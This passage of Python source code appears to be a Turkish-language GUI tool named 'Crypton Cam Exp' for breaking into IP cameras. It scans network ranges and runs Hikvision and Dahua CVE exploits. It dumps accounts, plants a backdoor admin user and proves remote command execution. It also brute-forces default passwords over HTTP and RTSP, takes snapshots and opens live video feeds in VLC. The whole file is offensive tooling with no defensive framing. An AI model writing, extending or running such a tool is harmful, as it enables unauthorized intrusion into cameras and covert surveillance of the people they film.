        self.check_bruteforce = tk.BooleanVar(value=True)
        self.check_rtsp = tk.BooleanVar(value=True)
        self.check_backdoor = tk.BooleanVar(value=True)
        ttk.Checkbutton(opts, text="Exploit testleri (Hikvision/Dahua)",
                        variable=self.check_exploits).pack(side="left",
                                                           padx=(0, 16))
        ttk.Checkbutton(opts, text="Kaba kuvvet (varsayılan şifreler)",
                        variable=self.check_bruteforce).pack(side="left",
                                                             padx=(0, 16))
        ttk.Checkbutton(opts, text="RTSP (554) anonim kontrol",
                        variable=self.check_rtsp).pack(side="left",
                                                       padx=(0, 16))
        ttk.Checkbutton(opts, text="🚪 Backdoor kullanıcı oluştur",
                        variable=self.check_backdoor).pack(side="left")

        # --- Buton çubuğu ---
        btns = tk.Frame(f, bg=self.C_PANEL)
        btns.pack(fill="x", padx=12, pady=(0, 8))
        self.scan_btn = ttk.Button(btns, text="🔍  CİHAZLARI TARA",
                                   style="Crypton.TButton",
                                   command=self.start_scan)
        self.scan_btn.pack(side="left", padx=(0, 8))
        self.stop_btn = ttk.Button(btns, text="⏹  DURDUR",
                                   style="Danger.TButton",
                                   command=self.stop_scan, state="disabled")
        self.stop_btn.pack(side="left", padx=(0, 8))
        self.access_btn = ttk.Button(btns, text="🎯  TAM TEST + 📸 GÖRÜNTÜ ÇAL",
                                     style="Blue.TButton",
                                     command=self.grab_selected)
        self.access_btn.pack(side="left", padx=(0, 8))
        self.watch_btn = ttk.Button(btns, text="▶  CANLI İZLE (VLC)",
                                    style="Blue.TButton",
                                    command=self.watch_selected)
        self.watch_btn.pack(side="left", padx=(0, 8))
        self.copy_btn = ttk.Button(btns, text="📋  RTSP URL",
                                   style="Blue.TButton",
                                   command=self.copy_rtsp_dialog)
        self.copy_btn.pack(side="left")

        # --- Cihaz tablosu ---
        cols = ("IP", "Port", "Marka", "Durum")
        wrap = tk.Frame(f, bg=self.C_BG)
        wrap.pack(fill="both", expand=True, padx=12, pady=(0, 4))
        self.tree = ttk.Treeview(wrap, columns=cols, show="headings",
                                 height=10)
        for c, w, a in zip(cols, (170, 90, 170, 460), "wwee"):
            self.tree.heading(c, text=c, anchor=a)
            self.tree.column(c, width=w, anchor=a, stretch=True)
        vsb = ttk.Scrollbar(wrap, orient="vertical", command=self.tree.yview)
        self.tree.configure(yscrollcommand=vsb.set)
        self.tree.pack(side="left", fill="both", expand=True)
        vsb.pack(side="right", fill="y")
        self.tree.tag_configure("hit", foreground=self.C_ACCENT)
        self.tree.tag_configure("warn", foreground=self.C_YELLOW)
        self.tree.tag_configure("info", foreground=self.C_TEXT)
        self.tree.bind("<Double-1>", self.on_select)

        ttk.Label(f, text="Çift tıkla → o cihaza odaklan + erişim dene; "
                          "veya satır seçip yukarıdaki butonları kullan",
                  style="Dim.TLabel").pack(anchor="w", padx=12, pady=(0, 8))

    def build_log_tab(self, f):
        self.log_box = scrolledtext.ScrolledText(
            f, bg=self.C_PANEL2, fg=self.C_TEXT,
            insertbackground=self.C_ACCENT, font=("Consolas", 10),
            state="disabled", bd=0, padx=10, pady=8)
        self.log_box.pack(fill="both", expand=True, padx=12, pady=12)
        for tag, color in (("ok", self.C_ACCENT), ("warn", self.C_YELLOW),
                           ("err", self.C_RED), ("info", self.C_BLUE),
                           ("plain", self.C_TEXT)):
            self.log_box.tag_configure(tag, foreground=color)

    def build_creds_tab(self, f):
        self.creds_box = scrolledtext.ScrolledText(
            f, bg=self.C_PANEL2, fg="#f9e2af",
            insertbackground=self.C_ACCENT, font=("Consolas", 10),
            state="disabled", bd=0, padx=10, pady=8)
        self.creds_box.pack(fill="both", expand=True, padx=12, pady=(12, 4))
        ttk.Button(f, text="💾  Sonuçları Kaydet "
                           "(crypton_cam_results.txt)",
                   style="Crypton.TButton",
                   command=self.save_results).pack(pady=8)

    # ---------------- Log / Sonuç -----------------
    def log(self, msg):
        def _app():
            self.log_box.configure(state="normal")
            tag = "plain"
            if any(e in msg for e in ("✅", "💥", "🎬", "📸", "🔓", "💾",
                                      "✓")):
                tag = "ok"
            elif "⚠" in msg or "🔑" in msg:
                tag = "warn"
            elif any(e in msg for e in ("✖", "❌", "Hata")):
                tag = "err"
            elif any(e in msg for e in ("ℹ", "🎯", "▶", "📦")):
                tag = "info"
            self.log_box.insert("end",
                                f"[{time.strftime('%H:%M:%S')}] {msg}\n",
                                tag)
            self.log_box.see("end")
            self.log_box.configure(state="disabled")
            # durum çubuğu son olayı gösterir
            self._set_status(msg)
        self.root.after(0, _app)

    def add_result(self, ip, port, brand, status):
        tag = "info"
        if any(e in status for e in ("💥", "GEÇERLİ", "🎬", "📸")):
            tag = "hit"
        elif "⚠" in status:
            tag = "warn"

        def _app():
            self.tree.insert("", "end", values=(ip, port, brand, status),
                             tags=(tag,))
            # otomatik en alta kaydır
            self.tree.yview_moveto(1.0)
        self.root.after(0, _app)

    def save_results(self):
        with open(CREDS_FILE, "w", encoding="utf-8") as fh:
            fh.write(self.creds_box.get("1.0", "end"))
        self.log(f"💾 Sonuçlar kaydedildi: {CREDS_FILE}")

    def on_select(self, event):
        sel = self.tree.selection()
        if not sel:
            return
        ip, port, brand, _ = self.tree.item(sel[0], "values")
        self.log(f"🎯 Odaklanıldı: {ip}:{port} ({brand}) - tam test başlıyor...")
        threading.Thread(target=self._full_test, args=(ip, port), daemon=True).start()

    # ---------------- Tarama -----------------
    def start_scan(self):
        target = self.entries["target"].get().strip()
        if not target:
            messagebox.showerror("Hata", "Hedef ağ/IP girin!")
            return
        self.scanning = True
        self.scan_btn.configure(state="disabled")
        self.stop_btn.configure(state="normal")
        threading.Thread(target=self._scan_worker, args=(target,), daemon=True).start()

    def stop_scan(self):
        self.scanning = False
        self.scan_btn.configure(state="normal")
        self.stop_btn.configure(state="disabled")
        self.log("⏹ Tarama durduruldu.")

    def _scan_worker(self, target):
        try:
            self.log(f"=== CRYPTON CAM EXP - TARAMA BAŞLIYOR: {target} ===")
            ports = []
            for p in self.entries["ports"].get().split(","):
                p = p.strip()
                if p.isdigit():
                    ports.append(int(p))
            timeout = float(self.entries["timeout"].get() or 2)
            threads = max(1, int(self.entries["threads"].get() or 50))

            try:
                net = ipaddress.ip_network(target, strict=False)
            except ValueError:
                self.log("❌ Geçersiz ağ formatı!")
                self._scan_finished()
                return

            hosts = list(net.hosts()) if net.num_addresses > 2 else [net.network_address]
            self.log(f"Ağ boyutu: {len(hosts)} IP, portlar: {ports}")

            q = queue.Queue()
            for ip in hosts:
                q.put(str(ip))

            def worker():
                while self.scanning:
                    try:
                        ip = q.get(timeout=1.0)
                    except queue.Empty:
                        break
                    try:
                        for port in ports:
                            if tcp_port_open(ip, port, timeout):
                                brand = detect_brand(ip, port,
                                                     https=(port == 443))
                                self.log(f"📡 Cihaz bulundu: {ip}:{port} ({brand})")
                                self.add_result(ip, port, brand, "Taranıyor...")
                                self._test_device(ip, port, brand)
                    finally:
                        q.task_done()

            workers = []
            for _ in range(min(threads, len(hosts) or 1)):
                t = threading.Thread(target=worker, daemon=True)
                t.start()
                workers.append(t)
            for t in workers:
                t.join()

            self.log("=== TARAMA TAMAMLANDI ===")
        except Exception as e:
            self.log(f"❌ Hata: {e}")
        finally:
            self._scan_finished()

    def _scan_finished(self):
        def _app():
            self.scanning = False
            self.scan_btn.configure(state="normal")
            self.stop_btn.configure(state="disabled")
        self.root.after(0, _app)

    # ---------------- Cihaz Testleri -----------------
    def _test_device(self, ip, port, brand):
        """Bir cihaza karşı tüm testleri çalıştırır."""
        if port == RTSP_PORT:
            self._rtsp_only_test(ip, brand)
            return

        https = (port == 443)
        creds = None

        # RTSP kontrolü (her kamerada 554'ü de dene)
        if self.check_rtsp.get():
            rt = rtsp_anon_access(ip)
            if rt == "anon_ok":
                self.add_result(ip, RTSP_PORT, brand,
                                "⚠ RTSP ANONİM ERİŞİM AÇIK!")
                self.log(f"⚠ {ip}:554 RTSP kimlik doğrulamasız açık erişim!")
            elif rt == "auth_required":
                self.log(f"ℹ {ip}:554 RTSP açık ama şifreli.")

        # Exploit testleri
        if self.check_exploits.get():
            brand = detect_brand(ip, port, https=https)
            self.log(f"🧪 {ip}:{port} exploit testleri ({brand})...")
            for fn in (exploit_hikvision_2017_7921,
                       exploit_hikvision_2021_36260,
                       exploit_dahua_backdoor):
                if not self.scanning:
                    return
                r = fn(ip, port)
                if r:
                    name, detail = r
                    self.log(f"💥 {ip}:{port} → {name} EXPLOIT ÇALIŞTI!")
                    # CVE-2017-7921: hesapları çek + backdoor kullanıcı aç
                    if "7921" in name:
                        dumped = hik_dump_users(ip, port)
                        if dumped:
                            creds = dumped[0]
                            acc = ", ".join(f"{u}/{p}" for u, p in dumped)
                            detail += f" | Çekilen hesaplar: {acc}"
                            self.log(f"🔓 {ip} hesaplar çekildi → {acc}")
                        if self.check_backdoor.get():
                            back = hik_add_backdoor_user(ip, port)
                            if back and hik_verify_creds(ip, port, *back):
                                creds = back
                                msg = (f"🚪 BACKDOOR KULLANICI AKTİF → "
                                       f"{back[0]} / {back[1]} (admin)")
                                detail += f" | {msg}"
                                self.log(f"🚪 {ip} {msg}")
                                self._report_cred(ip, port, msg)
                            else:
                                self.log(f"⚠ {ip} backdoor kullanıcı "
                                         f"oluşturulamadı.")
                        backup = hik_config_backup(ip, port)
                        if backup:
                            detail += f" | Konfig yedeği: {backup}"
                            self.log(f"💾 {ip} konfigürasyon yedeği alındı: "
                                     f"{backup}")
                    # CVE-2021-36260 RCE: komut çalıştırma kanıtı
                    elif "36260" in name and "KOMUT" in name:
                        out = hik_run_rce_command(ip, port, "id")
                        if out:
                            detail += f" | id çıktısı: {out}"
                            self.log(f"🧬 {ip} RCE kanıtı (id): {out}")
                    self.add_result(ip, port, brand, f"💥 {name}")
                    self._report_cred(ip, port, f"EXPLOIT: {name}\n{detail}")
                    self._try_access(ip, port, creds=creds,
                                     hik_auth=("7921" in name
                                               or "36260" in name))
                    return

        # Kaba kuvvet
        if self.check_bruteforce.get():
            creds = self._brute_force(ip, port, https)
            if creds:
                self._try_access(ip, port, creds=creds)

    def _rtsp_only_test(self, ip, brand):
        """Satır RTSP port'u (554) ise: anonim → Digest kaba kuvvet →
        canlı akış URL'si + snapshot."""
        self.log(f"ℹ {ip}:554 RTSP odaklı test başlıyor...")

        # 1) Anonim erişim
        r = try_rtsp_creds(ip)
        if r:
            self._rtsp_success(ip, brand, None, r)
            return

        # 2) RTSP Digest kaba kuvvet
        self.log(f"🔑 {ip}:554 RTSP şifreli → Digest kaba kuvvet "
                 f"({len(DEFAULT_CREDS)} deneme)...")
        for user, pwd in DEFAULT_CREDS:
            if not self.scanning:
                return
            r = try_rtsp_creds(ip, user, pwd)
            if r:
                self.log(f"✅ {ip}:554 RTSP GEÇERLİ → {user} / {pwd}")
                self._rtsp_success(ip, brand, (user, pwd), r)
                return

        self.add_result(ip, RTSP_PORT, brand,
                        "RTSP: varsayılan şifre tutmadı")
        self.log(f"✖ {ip}:554 RTSP erişimi otomatik sağlanamadı.")
        self.log(f"ℹ Elle deneme: rtsp://{ip}:554/Streaming/Channels/101 — "
                 f"'📋 RTSP URL' butonu ile adresi kopyalayıp VLC'de aç.")

    def _rtsp_success(self, ip, brand, creds, r):
        path, _atype = r
        if creds:
            self.creds_by_ip[ip] = creds
            url = f"rtsp://{creds[0]}:{creds[1]}@{ip}:{RTSP_PORT}{path}"
        else:
            url = f"rtsp://{ip}:{RTSP_PORT}{path}"
        self.rtsp_urls[ip] = url
        self.log(f"🎬 {ip} → RTSP AKIŞ ERİŞİMİ! (URL: {url})")
        self.add_result(ip, RTSP_PORT, brand, "🎬 Canlı akış erişimi!")
        self._report_cred(ip, RTSP_PORT, f"RTSP CANLI AKIŞ: {url}")
        snap = rtsp_snapshot_ffmpeg(ip, path, creds=creds)
        if snap:
            self.log(f"📸 {ip} kamera görüntüsü alındı (RTSP) → {snap}")
            self.add_result(ip, RTSP_PORT, brand, "📸 Görüntü alındı!")
            self._report_cred(ip, RTSP_PORT, f"SNAPSHOT (RTSP): {snap}")
            self._show_snapshot(snap)
        else:
            hint = "" if shutil.which("ffmpeg") else \
                " (ffmpeg kurulu değil: sudo apt install ffmpeg)"
            self.log(f"ℹ {ip} akış hazır — foto çekilemedi{hint}. "
                     f"'▶ Canlı İzle (VLC)' ile izleyebilirsin.")

    def _brute_force(self, ip, port, https):
        """Bulgu: (user, pwd) tuple veya None döndürür."""
        # Önce şifresiz erişim: ana sayfa zaten 200 dönüyorsa HTTP auth yoktur,
        # Basic/Digest denemesi yanlış pozitif üretir -> form girişine geç.
        code, body, hdrs = http_get(ip, port, "/", https=https)
        www_auth = hdrs.get("WWW-Authenticate") if hdrs else None
        if code == 200 and not www_auth:
            self.log(f"ℹ {ip}:{port} HTTP auth yok (form/JS girişi). "
                     "Form girişi deneniyor...")
            return self._form_brute_force(ip, port, https)

        self.log(f"🔑 {ip}:{port} kaba kuvvet başlıyor ({len(DEFAULT_CREDS)} deneme)...")
        for user, pwd in DEFAULT_CREDS:
            if not self.scanning:
                return None
            if try_basic_and_digest(ip, port, user, pwd, https=https):
                msg = f"GEÇERLİ BULUNDU → {user} / {pwd}"
                self.log(f"✅ {ip}:{port} {msg}")
                self.add_result(ip, port, "Giriş", msg)
                self._report_cred(ip, port, msg)
                return (user, pwd)
        self.add_result(ip, port, "Giriş", "Varsayılan şifre tutmadı")
        self.log(f"✖ {ip}:{port} varsayılan şifrelerden hiçbiri tutmadı.")
        return None

    def _form_brute_force(self, ip, port, https):
        """Form tabanlı giriş yapan cihazlar için yaygın endpoint'leri dener."""
        form_paths = ["/login", "/api/login", "/login.cgi", "/webui/login",
                      "/form/login", "/doc/page/login.asp"]
        for user, pwd in DEFAULT_CREDS[:20]:
            if not self.scanning:
                return None
            for path in form_paths:
                body = f"username={user}&password={pwd}"
                code, resp = http_post(ip, port, path, body,
                                       {"Content-Type":
                                        "application/x-www-form-urlencoded"})
                if code in (200, 302) and ("success" in resp.lower()
                                           or "true" in resp.lower()):
                    msg = f"FORM GİRİŞİ GEÇERLİ → {user} / {pwd} ({path})"
                    self.log(f"✅ {ip}:{port} {msg}")
                    self.add_result(ip, port, "Giriş", msg)
                    self._report_cred(ip, port, msg)
                    return (user, pwd)
        return None

    # ---------------- GERÇEK ERİŞİM -----------------
    def _try_access(self, ip, port, creds=None, https=False, hik_auth=False):
        """Bulunan hesap/açık ile kameraya GERÇEK erişim sağlar:
        RTSP canlı akış URL'si + snapshot görüntüsü."""
        brand = detect_brand(ip, port, https=https)
        if creds:
            self.creds_by_ip[ip] = creds
        rtsp_path = None

        # 1) RTSP canlı akış
        if creds:
            r = try_rtsp_creds(ip, creds[0], creds[1])
        else:
            r = try_rtsp_creds(ip)
        if r:
            rtsp_path, atype = r
            if creds:
                rtsp_url = f"rtsp://{creds[0]}:{creds[1]}@{ip}:{RTSP_PORT}" \
                           f"{rtsp_path}"
            else:
                rtsp_url = f"rtsp://{ip}:{RTSP_PORT}{rtsp_path}"
            self.rtsp_urls[ip] = rtsp_url
            self.log(f"🎬 {ip} → RTSP AKIŞ ERİŞİMİ AÇIK! "
                     f"(VLC > Ağ Akışı Aç: {rtsp_url})")
            self.add_result(ip, RTSP_PORT, brand, "🎬 Canlı akış erişimi!")
            self._report_cred(ip, RTSP_PORT, f"RTSP CANLI AKIŞ: {rtsp_url}")

        # 2) Snapshot (tek kare) - önce HTTP
        auth_param = HIK_AUTH_PARAM if hik_auth else None
        snap = fetch_http_snapshot(ip, port, creds=creds, https=https,
                                   auth_param=auth_param)
        method = "HTTP"
        if not snap:
            # olmazsa RTSP + ffmpeg ile kare yakala
            snap = rtsp_snapshot_ffmpeg(ip, rtsp_path or "/Streaming/Channels/101",
                                        creds=creds)
            method = "RTSP"
        if snap:
            self.log(f"📸 {ip} kamera görüntüsü alındı ({method}) → {snap}")
            self.add_result(ip, port, brand, "📸 Görüntü alındı!")
            self._report_cred(ip, port, f"SNAPSHOT ({method}): {snap}")
            self._show_snapshot(snap)
        elif rtsp_path or creds:
            hint = "" if shutil.which("ffmpeg") else \
                " (ffmpeg kurulu değil: sudo apt install ffmpeg)"
            self.log(f"ℹ {ip} akış erişilebilir ama foto çekilemedi{hint}. "
                     f"'▶ Canlı İzle (VLC)' ile izleyebilirsin.")

    def copy_rtsp_dialog(self, ip=None, port=None):
        """RTSP URL'sini panoya kopyalama / elle düzenleme / VLC ile açma.
        Bulunan hesap varsa URL'ye otomatik gömülür (VLC şifre sormaz)."""
        if ip is None:
            sel = self.tree.selection()
            if sel:
                vals = self.tree.item(sel[0], "values")
                ip = vals[0]
            else:
                ip = ""
        known = self.rtsp_urls.get(ip, "")
        saved_creds = self.creds_by_ip.get(ip, ("", ""))
        # başlangıç değerleri
        default_path = urlparse(known).path if known else \
            "/Streaming/Channels/101"
        if not default_path:
            default_path = "/Streaming/Channels/101"
        user0 = saved_creds[0] if saved_creds else ""
        pwd0 = saved_creds[1] if len(saved_creds) > 1 else ""

        dlg = tk.Toplevel(self.root)
        dlg.title("RTSP URL — Kopyala / Elle Gir")
        dlg.configure(bg=self.C_BG)
        dlg.geometry("700x420")
        dlg.transient(self.root)

        url_var = tk.StringVar()
        user_var = tk.StringVar(value=user0)
        pwd_var = tk.StringVar(value=pwd0)
        path_var = tk.StringVar(value=default_path)

        def rebuild(*_):
            u = user_var.get().strip()
            p = pwd_var.get()
            auth = f"{u}:{p}@" if u else ""
            path = path_var.get().strip() or "/"
            url_var.set(f"rtsp://{auth}{ip}:{RTSP_PORT}{path}"
                        if ip else f"rtsp://{auth}127.0.0.1:{RTSP_PORT}{path}")

        user_var.trace_add("write", rebuild)
        pwd_var.trace_add("write", rebuild)
        path_var.trace_add("write", rebuild)

        ttk.Label(dlg, text="RTSP adresi (şifre URL'ye gömülü):",
                  style="Header.TLabel").pack(anchor="w", padx=16,
                                              pady=(12, 4))
        url_entry = tk.Entry(dlg, textvariable=url_var, bg=self.C_PANEL2,
                             fg=self.C_TEXT, insertbackground=self.C_TEXT,
                             relief="flat", font=("Consolas", 10),
                             highlightthickness=1,
                             highlightbackground=self.C_BORDER,
                             highlightcolor=self.C_BLUE)
        url_entry.pack(fill="x", padx=16, ipady=6)

        cred_row = tk.Frame(dlg, bg=self.C_BG)
        cred_row.pack(fill="x", padx=16, pady=(8, 0))
        ttk.Label(cred_row, text="Kullanıcı:", style="Dim.TLabel"
                  ).pack(side="left", padx=(0, 4))
        tk.Entry(cred_row, textvariable=user_var, bg=self.C_PANEL2,
                 fg=self.C_TEXT, insertbackground=self.C_TEXT,
                 relief="flat", width=16, font=("Consolas", 10)
                 ).pack(side="left", padx=(0, 12))
        ttk.Label(cred_row, text="Şifre:", style="Dim.TLabel"
                  ).pack(side="left", padx=(0, 4))
        tk.Entry(cred_row, textvariable=pwd_var, bg=self.C_PANEL2,
                 fg=self.C_TEXT, insertbackground=self.C_TEXT,
                 relief="flat", width=16, font=("Consolas", 10),
                 show="•").pack(side="left", padx=(0, 12))
        ttk.Label(cred_row,
                  text="(boş bırak = kimlik doğrulamasız deneme)",
                  style="Dim.TLabel").pack(side="left")

        ttk.Label(dlg, text="Akış yolu:", style="Dim.TLabel"
                  ).pack(anchor="w", padx=16, pady=(8, 2))
        path_row = tk.Frame(dlg, bg=self.C_BG)
        path_row.pack(fill="x", padx=16)
        path_entry = tk.Entry(path_row, textvariable=path_var,
                              bg=self.C_PANEL2, fg=self.C_TEXT,
                              insertbackground=self.C_TEXT, relief="flat",
                              width=42, font=("Consolas", 10))
        path_entry.pack(side="left", fill="x", expand=True)

        lbl = ttk.Label(dlg, text="", style="Dim.TLabel")
        lbl.pack(anchor="w", padx=16, pady=(4, 0))

        def do_copy():
            self.root.clipboard_clear()
            self.root.clipboard_append(url_var.get().strip())
            self.root.update()
            lbl.configure(text="✅ Panoya kopyalandı! VLC'de "
                               "Medya → Ağ Akışı Aç → Ctrl+V ile yapıştır.")
            self.log(f"📋 RTSP URL panoya kopyalandı: {url_var.get().strip()}")

        def do_vlc():
            url = url_var.get().strip()
            if url.startswith("rtsp://"):
                if ip:
                    self.rtsp_urls[ip] = url
                    if user_var.get().strip():
                        self.creds_by_ip[ip] = (user_var.get().strip(),
                                                pwd_var.get())
                self._launch_vlc(ip or "kamera", url)

        bar = tk.Frame(dlg, bg=self.C_BG)
        bar.pack(fill="x", padx=16, pady=(10, 4))
        ttk.Button(bar, text="📋  Panoya Kopyala", style="Crypton.TButton",
                   command=do_copy).pack(side="left", padx=(0, 8))
        ttk.Button(bar, text="▶  VLC ile Aç", style="Blue.TButton",
                   command=do_vlc).pack(side="left")

        ttk.Label(dlg, text="Hızlı yol ekle (tıkla → yola yazılır):",
                  style="Dim.TLabel").pack(anchor="w", padx=16, pady=(8, 2))
        quick_row = tk.Frame(dlg, bg=self.C_BG)
        quick_row.pack(fill="x", padx=16)
        quick = ["/Streaming/Channels/101", "/Streaming/Channels/1",
                 "/h264", "/live/ch00_0", "/onvif1",
                 "/cam/realmonitor?channel=1&subtype=0", "/"]
        for p in quick:
            ttk.Button(quick_row, text=p, style="Ghost.TButton",
                       command=lambda pp=p: path_var.set(pp)
                       ).pack(side="left", padx=2, pady=2)

        ttk.Label(dlg, text="İpucu: Hikvision → /Streaming/Channels/101  •  "
                            "Dahua → /cam/realmonitor?channel=1&subtype=0  •  "
                            "Axis → /h264",
                  style="Dim.TLabel").pack(anchor="w", padx=16, pady=(8, 0))
        rebuild()

    def _show_snapshot(self, path):
        """Alınan görüntüyü harici görüntüleyici ile aç."""
        try:
            if os.name == "nt":
                os.startfile(path)          # noqa
            else:
                subprocess.Popen(["xdg-open", path],
                                 stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL)
        except Exception:
            pass

    def _full_test(self, ip, port):
        """Tabloda çift tıklanınca tek cihaza odaklı tam test + erişim."""
        key = (ip, port)
        if key in getattr(self, "_testing", set()):
            self.log(f"ℹ {ip}:{port} için test zaten çalışıyor...")
            return
        if not hasattr(self, "_testing"):
            self._testing = set()
        self._testing.add(key)
        try:
            saved = self.scanning
            self.scanning = True
            brand = detect_brand(ip, port, https=(port == 443))
            self._test_device(ip, port, brand)
            if not saved:
                self.scanning = False
        finally:
            self._testing.discard(key)

    def grab_selected(self):
        """Listeden seçili cihaza tam test + gerçek erişim uygular."""
        sel = self.tree.selection()
        if not sel:
            messagebox.showinfo("Bilgi", "Önce listeden bir cihaz satırı "
                                         "seçin.")
            return
        ip, port, brand, _ = self.tree.item(sel[0], "values")
        self.log(f"🎯 {ip}:{port} seçildi → tam test + görüntü çalma...")
        threading.Thread(target=self._full_test, args=(ip, int(port)),
                         daemon=True).start()

    # ---------------- CANLI İZLEME (VLC) -----------------
    def _ensure_vlc(self):
        """VLC kurulu değilse otomatik kurar (Kali/Debian)."""
        if shutil.which("vlc"):
            return True
        self.log("📦 VLC bulunamadı → otomatik kuruluyor (apt)...")
        apt = shutil.which("apt-get") or shutil.which("apt")
        if not apt:
            self.log("❌ apt bulunamadı; VLC'yi elle kurun: "
                     "sudo apt install -y vlc")
            return False
        try:
            subprocess.run([apt, "install", "-y", "vlc"], timeout=600,
                           stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL)
        except Exception as e:
            self.log(f"❌ VLC kurulum hatası: {e}")
            return False
        if shutil.which("vlc"):
            self.log("✅ VLC kuruldu.")
            return True
        self.log("❌ VLC kurulumu doğrulanamadı.")
        return False

    def _launch_vlc(self, ip, url):
        if not self._ensure_vlc():
            return
        self.log(f"▶ {ip} → VLC ile canlı izleme başlatılıyor: {url}")
        try:
            subprocess.Popen(["vlc", "--rtsp-tcp", url],
                             stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL)
        except Exception as e:
            self.log(f"❌ VLC başlatılamadı: {e}")

    def watch_selected(self):
        """Seçili kamerayı VLC üzerinden canlı izler.
        URL yoksa önce tam test çalıştırıp erişimi elde etmeye çalışır."""
        sel = self.tree.selection()
        if not sel:
            messagebox.showinfo("Bilgi", "Önce listeden bir cihaz satırı "
                                         "seçin.")
            return
        ip, port, brand, _ = self.tree.item(sel[0], "values")

        def _worker():
            if ip not in self.rtsp_urls:
                self.log(f"ℹ {ip} için akış URL'si yok → önce tam test "
                         f"çalıştırılıyor...")
                self._full_test(ip, int(port))
            if ip in self.rtsp_urls:
                self.root.after(0, lambda: self._launch_vlc(ip,
                                                            self.rtsp_urls[ip]))
            else:
                self.log(f"✖ {ip} için otomatik akış erişimi sağlanamadı → "
                         f"RTSP URL penceresi açılıyor (elle gir/kopyala).")
                self.root.after(0, lambda: self.copy_rtsp_dialog(ip, port))

        threading.Thread(target=_worker, daemon=True).start()

    def _report_cred(self, ip, port, text):
        entry = (f"=== CRYPTON BULGU ===\n"
                 f"Hedef   : {ip}:{port}\n"
                 f"Sonuç   : {text}\n"
                 f"Zaman   : {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
                 + "-" * 45)

        def _app():
            self.creds_box.configure(state="normal")
            self.creds_box.insert("end", entry + "\n")
            self.creds_box.see("end")
            self.creds_box.configure(state="disabled")
        self.root.after(0, _app)
        try:
            with open(CREDS_FILE, "a", encoding="utf-8") as fh:
                fh.write(entry + "\n")
        except Exception:
            pass


if __name__ == "__main__":
    root = tk.Tk()
    app = CryptonCamExp(root)
    root.mainloop()
